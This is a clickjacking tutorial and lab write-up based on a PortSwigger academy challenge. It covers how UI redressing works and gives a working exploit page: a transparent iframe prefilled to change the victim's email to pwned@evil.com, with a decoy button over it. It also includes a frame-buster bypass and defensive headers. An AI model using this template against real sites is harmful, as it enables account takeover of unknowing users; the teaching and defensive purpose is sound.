# Web Security: Clickjacking & UI Redressing Playbook

- **Category:** Web Application Security & Client-Side Exploitation
- **Skill Level:** Intermediate
- **Primary Concepts:** UI Redressing Architecture, Transparent Iframe Overlays, CSS Absolute Positioning & Z-Index Layering, Form Input Parameter Autofill, Anti-Framing Defenses (CSP `frame-ancestors`, `X-Frame-Options`)
- **Case Study:** PortSwigger Web Security Academy — Clickjacking with Form Input Data Prefilled from a URL Parameter (`pwned@evil.com`)

---

## 1. Theoretical Foundations

### 1.1 UI Redressing Mechanics
**Clickjacking** (also known as a User Interface Redressing attack) occurs when an attacker uses multiple transparent or opaque layers to trick a user into clicking on a button or link on another page when they were intending to click on the top-level page.

```
+─────────────────────────────────────────────────────────────+
| Attacker Page (Decoy UI)                                    |
|                                                             |
|   [ WIN $1000 CASH PRIZE! CLICK HERE ]  <-- User sees this  |
|                                                             |
| ┌─────────────────────────────────────────────────────────┐ |
| │ Transparent <iframe> (Opacity: 0.0001, z-index: 2)      │ |
| │                                                         │ |
| │   [ Delete Account / Change Email ]   <-- Actual Click  │ |
| └─────────────────────────────────────────────────────────┘ |
+─────────────────────────────────────────────────────────────+
```

### 1.2 Form Prefilling via URL Parameters
Clickjacking becomes devastating when sensitive state-changing forms accept values via `GET` query parameters (e.g., `/my-account/change-email?email=pwned@evil.com`):
1. The attacker embeds the target page inside an `<iframe>` with the URL prefilled to the attacker's email.
2. The form loads with the attacker's value populated in the text field.
3. The only user interaction required is a single click on the submit button.
4. The attacker aligns a decoy button (e.g., "Click to play game") directly above the invisible "Update Email" button.
5. When the victim clicks, the browser routes the click to the underlying iframe, executing the account takeover.

---

## 2. Case Study: Prefilled Form Clickjacking

### Challenge Scenario
- **Target Application:** Vulnerable user account settings portal.
- **Vulnerability:** 
  1. The "Change Email" page accepts prefilled inputs from URL parameters.
  2. The site does not set any anti-framing headers (`X-Frame-Options` or CSP `frame-ancestors`).
- **Attacker Goal:** Trick an authenticated victim into changing their email address to `pwned@evil.com`.

### Exploit HTML Template (Exploit Server)
```html
<style>
    iframe {
        position: relative;
        width: 700px;
        height: 500px;
        opacity: 0.0001; /* Invisible to the victim */
        z-index: 2;
    }
    .decoy {
        position: absolute;
        top: 310px;      /* Aligned precisely over the submit button */
        left: 80px;
        z-index: 1;
        width: 150px;
        height: 40px;
        background-color: #28a745;
        color: white;
        font-weight: bold;
        text-align: center;
        line-height: 40px;
        border-radius: 5px;
        cursor: pointer;
    }
</style>

<div class="decoy">Claim Free Gift!</div>

<iframe src="https://vulnerable-site.net/my-account/change-email?email=pwned@evil.com"></iframe>
```

### Alignment Methodology
1. **Initial Calibration:** Set `opacity: 0.5` on the iframe during local testing to visually see both the decoy button and the underlying form button.
2. **Coordinate Tuning:** Adjust `top` and `left` CSS offsets until the center of the decoy element aligns with the sensitive button.
3. **Weaponization:** Set `opacity: 0.0001` (or `0`) and deliver the exploit link to the victim.

---

## 3. Systematic Clickjacking Audit Checklist

```
[ Target Web Application Endpoint ]
                  │
                  ▼
   [ Step 1: Check HTTP Response Headers ]
   • Is `Content-Security-Policy: frame-ancestors ...` present?
     ├── YES ──> Check if 'none' or 'self'. If yes -> NOT VULNERABLE.
     └── NO  ──> Check `X-Frame-Options`.
                  │
                  ▼
   [ Step 2: Check X-Frame-Options ]
   • Is `X-Frame-Options: DENY` or `SAMEORIGIN` present?
     ├── YES ──> Browser blocks cross-origin framing -> NOT VULNERABLE.
     └── NO  ──> TARGET CAN BE FRAMED!
                  │
                  ▼
   [ Step 3: Identify High-Impact Target Actions ]
   • Can critical actions be performed with 1 or 2 clicks?
     - Email change / Password reset request
     - API key generation / OAuth approval
     - Transfer funds / Delete account
                  │
                  ▼
   [ Step 4: Parameter Prefilling Audit ]
   • Can input fields be populated via URL query parameters or cookies?
                  │
                  ▼
   [ Step 5: Test Frame Buster Scripts (If Any) ]
   • Are there JS frame busters (`if (top != self) top.location = self.location`)?
     - Bypass using iframe sandbox: `<iframe sandbox="allow-forms allow-scripts">`
```

---

## 4. Defensive & Real-World Remediation

### 4.1 Modern Defense: Content Security Policy (`frame-ancestors`)
The official W3C standard for framing control is the CSP `frame-ancestors` directive:
```http
Content-Security-Policy: frame-ancestors 'none';
```
- `'none'`: Disallows any domain (including the site itself) from embedding the page in an iframe. Recommended for sensitive portals.
- `'self'`: Allows only same-origin framing.
- `https://trusted-partner.com`: Whitelists specific authorized partner domains.

### 4.2 Legacy Defense: `X-Frame-Options` Header
For legacy browser support, supply:
```http
X-Frame-Options: DENY
```
*(Or `X-Frame-Options: SAMEORIGIN` if same-origin framing is required).*

### 4.3 SameSite Cookie Attribute
Ensure session cookies include `SameSite=Lax` or `SameSite=Strict`. In modern browsers, `SameSite` prevents cookies from being sent in cross-origin iframe contexts, ensuring that even if an attacker frames the site, the request executes unauthenticated.

### 4.4 Confirmation Challenges for Critical Actions
Require re-authentication (current password) or a unique CSRF token combined with an interactive modal confirmation before completing sensitive administrative actions.
